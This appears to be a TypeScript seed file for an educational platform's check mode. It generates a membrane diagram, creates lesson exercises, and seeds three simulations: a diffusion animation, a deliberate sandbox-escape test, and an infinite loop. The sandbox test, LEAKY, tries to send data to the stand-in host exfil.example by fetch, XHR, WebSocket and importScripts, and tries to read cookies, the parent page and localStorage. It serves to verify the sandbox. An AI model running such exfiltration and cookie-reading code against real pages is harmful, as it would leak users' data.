import { deflateSync } from "node:zlib";
import { withFixedIds, type Database } from "../db/database";
import type { MediaStore } from "../services";
import { exercises, exerciseInput, simulationInput } from "../exercises";
import { media } from "../media";

function crc32(buf: Buffer) {
  let c, crc = ~0;
  for (const b of buf) {
    c = (crc ^ b) & 0xff;
    for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    crc = (crc >>> 8) ^ c;
  }
  return ~crc >>> 0;
}
function chunk(type: string, data: Buffer) {
  const head = Buffer.alloc(4);
  head.writeUInt32BE(data.length);
  const body = Buffer.concat([Buffer.from(type), data]);
  const tail = Buffer.alloc(4);
  tail.writeUInt32BE(crc32(body));
  return Buffer.concat([head, body, tail]);
}
type Rgb = [number, number, number];
// The picture is content, not a page: it is drawn in the design's colours (design/tokens.css) so it sits well on them.
const SURFACE: Rgb = [0xff, 0xff, 0xff];
const BRAND: Rgb = [0x2e, 0x7d, 0x5b];
const ACCENT: Rgb = [0xc9, 0x8a, 0x2b];

/** A picture to draw boxes and discs on, written out as a PNG. */
function picture(w: number, h: number, background: Rgb) {
  const px = Buffer.alloc(w * h * 3);
  const dot = (x: number, y: number, c: Rgb) => {
    if (x >= 0 && x < w && y >= 0 && y < h) px.set(c, (y * w + x) * 3);
  };
  const box = (x0: number, y0: number, x1: number, y1: number, c: Rgb) => {
    for (let y = y0; y < y1; y++) for (let x = x0; x < x1; x++) dot(x, y, c);
  };
  box(0, 0, w, h, background);
  return {
    box,
    disc(cx: number, cy: number, r: number, c: Rgb) {
      for (let y = cy - r; y <= cy + r; y++) for (let x = cx - r; x <= cx + r; x++) if ((x - cx) ** 2 + (y - cy) ** 2 <= r * r) dot(x, y, c);
    },
    png() {
      const ihdr = Buffer.alloc(13);
      ihdr.writeUInt32BE(w, 0);
      ihdr.writeUInt32BE(h, 4);
      ihdr.set([8, 2, 0, 0, 0], 8);
      const rows = Buffer.concat(Array.from({ length: h }, (_, y) => Buffer.concat([Buffer.from([0]), px.subarray(y * w * 3, (y + 1) * w * 3)])));
      return new Uint8Array(Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), chunk("IHDR", ihdr), chunk("IDAT", deflateSync(rows)), chunk("IEND", Buffer.alloc(0))]));
    },
  };
}

/** Particles crossing a membrane: many on the crowded side, few on the sparse side, some in its channels. The same picture every time. */
function particlesCrossingAMembrane() {
  const w = 960, h = 540, r = 13, wall = 20, left = w / 2 - wall / 2;
  const p = picture(w, h, SURFACE);
  const channels = [110, 270, 430];
  p.box(left, 0, left + wall, h, BRAND);
  for (const y of channels) p.box(left, y - 2 * r, left + wall, y + 2 * r, SURFACE);
  let seed = 7;
  const next = () => (seed = (seed * 1103515245 + 12345) % 2 ** 31) / 2 ** 31;
  const placed: [number, number][] = [];
  const scatter = (count: number, from: number, to: number) => {
    for (let n = 0, tries = 0; n < count && tries < 2000; tries++) {
      const x = Math.round(from + r + next() * (to - from - 2 * r)), y = Math.round(2 * r + next() * (h - 4 * r));
      if (placed.some(([a, b]) => (a - x) ** 2 + (b - y) ** 2 < (3 * r) ** 2)) continue;
      placed.push([x, y]);
      p.disc(x, y, r, ACCENT);
      n++;
    }
  };
  scatter(46, 0, left - r);
  scatter(7, left + wall + r, w);
  p.disc(left + wall / 2, channels[0], r, ACCENT);
  p.disc(left + wall / 2, channels[2], r, ACCENT);
  return p.png();
}

/**
 * Check mode: one picture in the library, placed in the published Diffusion Lesson. Its id is
 * fixed (taken from far past the ids seed() uses), so its page has the same address on every
 * server instance.
 */
export function seedMedia(db: Database, store: MediaStore, secret: string) {
  return withFixedIds(() => seedPicture(db, store, secret), 0x1000);
}

async function seedPicture(db: Database, store: MediaStore, secret: string) {
  const md = media(db, store, secret);
  if ((await md.library()).length > 0) return;
  const up = await md.upload({ title: "Particles crossing a membrane", filename: "particles.png", data: particlesCrossingAMembrane() });
  const lesson = (await db.query<{ id: string }>("SELECT id FROM lessons WHERE title = 'Diffusion' LIMIT 1"))[0];
  if (up.ok && lesson) await md.place(lesson.id, up.id);
  // A published visualization-based Exercise on that picture, with a question beside it, in the Membranes Module.
  // The picture's id and this Exercise's are the ones src/check/example.ts names: keep their order.
  const mod = (await db.query<{ id: string }>("SELECT id FROM modules WHERE name = 'Membranes' LIMIT 1"))[0];
  if (!up.ok || !mod) return;
  const x = exercises(db);
  const input = await x.input({
    title: "Find the channel", type: "visualization", instructions: "Look at the picture, then answer.", prompt: "Click the channel in the membrane.",
    visualization: up.id, areaX: "0.3", areaY: "0.2", areaW: "0.4", areaH: "0.6", points: "1",
    correctFeedback: "Yes, that is the channel.", incorrectFeedback: "Not there. Look at the wall between the two sides.",
    questions: [{ text: "Particles move from the crowded side to the sparse side.", format: "true-false", truth: "true" }],
  });
  if (!input.ok) throw new Error(input.error);
  const made = await x.create({ moduleId: mod.id }, input.value);
  if (made) await x.publish(made.id);
  // Published Exercises of the other types, so their pages can be opened: a label-the-diagram (…1003) and an Ordering
  // (…1005). Keep their order: the factory opens the label-the-diagram Exercise at …1003.
  const make = async (raw: Parameters<typeof exerciseInput>[0]) => {
    const r = exerciseInput(raw);
    if (!r.ok) throw new Error(r.error);
    const e = await x.create({ moduleId: mod.id }, r.value);
    if (e) await x.publish(e.id);
  };
  await make({ title: "Label the membrane", type: "label-diagram", instructions: "Drag each label onto the picture.", prompt: "Place the labels.", fields: { vizId: [up.id], labelText: ["Crowded side", "Membrane wall"], labelX: ["0.2", "0.5"], labelY: ["0.5", "0.5"] } });
  await make({ title: "Order the steps of spreading", type: "ordering", instructions: "Put the steps in order.", prompt: "Arrange the steps.", fields: { step: ["Particles are crowded on one side", "Particles move at random", "Particles spread out evenly"] } });
  await seedSimulations(db);
}

const DIFFUSION = `
var g = simulation.canvas.getContext("2d"), W = simulation.canvas.width, H = simulation.canvas.height, ps = [], crossed = 0;
function fill() { ps = []; for (var i = 0; i < simulation.settings.crowd; i++) ps.push({ x: Math.random() * (W / 2 - 10), y: Math.random() * H }); crossed = 0; }
fill();
simulation.onChange(fill);
setInterval(function () {
  g.fillStyle = "#FFFFFF"; g.fillRect(0, 0, W, H);
  g.fillStyle = "#2E7D5B"; g.fillRect(W / 2 - 4, 0, 8, H);
  g.fillStyle = "#C98A2B";
  ps.forEach(function (p) {
    var was = p.x < W / 2;
    p.x = Math.min(W - 3, Math.max(3, p.x + (Math.random() - 0.4) * 6)); p.y = Math.min(H - 3, Math.max(3, p.y + (Math.random() - 0.5) * 6));
    if (was && p.x > W / 2) crossed++;
    g.beginPath(); g.arc(p.x, p.y, 3, 0, 7); g.fill();
  });
  simulation.report("Particles: " + ps.length + ", crossed so far: " + crossed);
}, 120);
`;

/** A Simulation that tries to send data out and read what is not its own, and says what happened to each try. */
const LEAKY = `
var out = [], jobs = [];
function note(name, v) { out.push(name + ": " + v); }
jobs.push(fetch("https://exfil.example/steal?c=secret").then(function () { note("fetch", "SENT"); }, function () { note("fetch", "blocked"); }));
jobs.push(new Promise(function (done) {
  try {
    var x = new XMLHttpRequest(); x.open("GET", "https://exfil.example/xhr"); x.onload = function () { note("xhr", "SENT"); done(); }; x.onerror = function () { note("xhr", "blocked"); done(); }; x.send();
  } catch (e) { note("xhr", "blocked"); done(); }
}));
jobs.push(new Promise(function (done) {
  try { var ws = new WebSocket("wss://exfil.example/ws"); ws.onopen = function () { note("websocket", "SENT"); done(); }; ws.onerror = function () { note("websocket", "blocked"); done(); }; } catch (e) { note("websocket", "blocked"); done(); }
}));
try { importScripts("https://exfil.example/more.js"); note("import", "SENT"); } catch (e) { note("import", "blocked"); }
try { note("cookie", document.cookie ? "READ " + document.cookie : "empty"); } catch (e) { note("cookie", "no access"); }
try { note("parent", self.parent.document.title ? "READ" : "empty"); } catch (e) { note("parent", "no access"); }
try { note("storage", localStorage.length >= 0 ? "READ" : ""); } catch (e) { note("storage", "no access"); }
try { note("eval", eval("1 + 1") === 2 ? "RAN" : ""); } catch (e) { note("eval", "blocked"); }
note("origin", String(self.origin));
Promise.all(jobs).then(function () { out.sort(); simulation.report(out.join(" | ")); });
`;

/** A Simulation that never gives control back. */
const FROZEN = `while (true) {}`;

/**
 * Check mode: published Simulation Exercises in the Membranes Module, so the Exercise page has one to run:
 * a small diffusion model, one that tries to leak, and one that freezes. Their ids come after the others.
 */
export async function seedSimulations(db: Database) {
  const mod = (await db.query<{ id: string }>("SELECT id FROM modules WHERE name = 'Membranes' LIMIT 1"))[0];
  if (!mod) return;
  const x = exercises(db);
  const make = async (title: string, prompt: string, code: string, adjustable: unknown[], questions: unknown[]) => {
    const r = simulationInput({ title, prompt, instructions: "Run the simulation, change the setting, then answer.", simulation: { code, adjustable }, questions, correctFeedback: "Well observed.", incorrectFeedback: "Run it again and watch the particles." });
    if (!r.ok) throw new Error(r.error);
    const e = await x.create({ moduleId: mod.id }, r.value);
    if (e) await x.publish(e.id);
  };
  await make(
    "Trace the transport path", "Watch the particles move across the membrane, then answer.", DIFFUSION,
    [{ id: "crowd", label: "Particles on the crowded side", min: 10, max: 120, step: 10, value: 60 }],
    [{ text: "More particles on one side makes more of them cross.", format: "true-false", truth: "true" }, { text: "What moves the particles across?", format: "choice", options: ["Random movement", "Sunlight"], correct: "0" }],
  );
  await make("Simulation that tries to leak", "This simulation tries to send data out and read the page.", LEAKY, [], [{ text: "Did the simulation say it could send data out?", format: "true-false", truth: "false" }]);
  await make("Simulation that freezes", "This simulation never finishes starting.", FROZEN, [], [{ text: "The page still works when the simulation does not.", format: "true-false", truth: "true" }]);
}
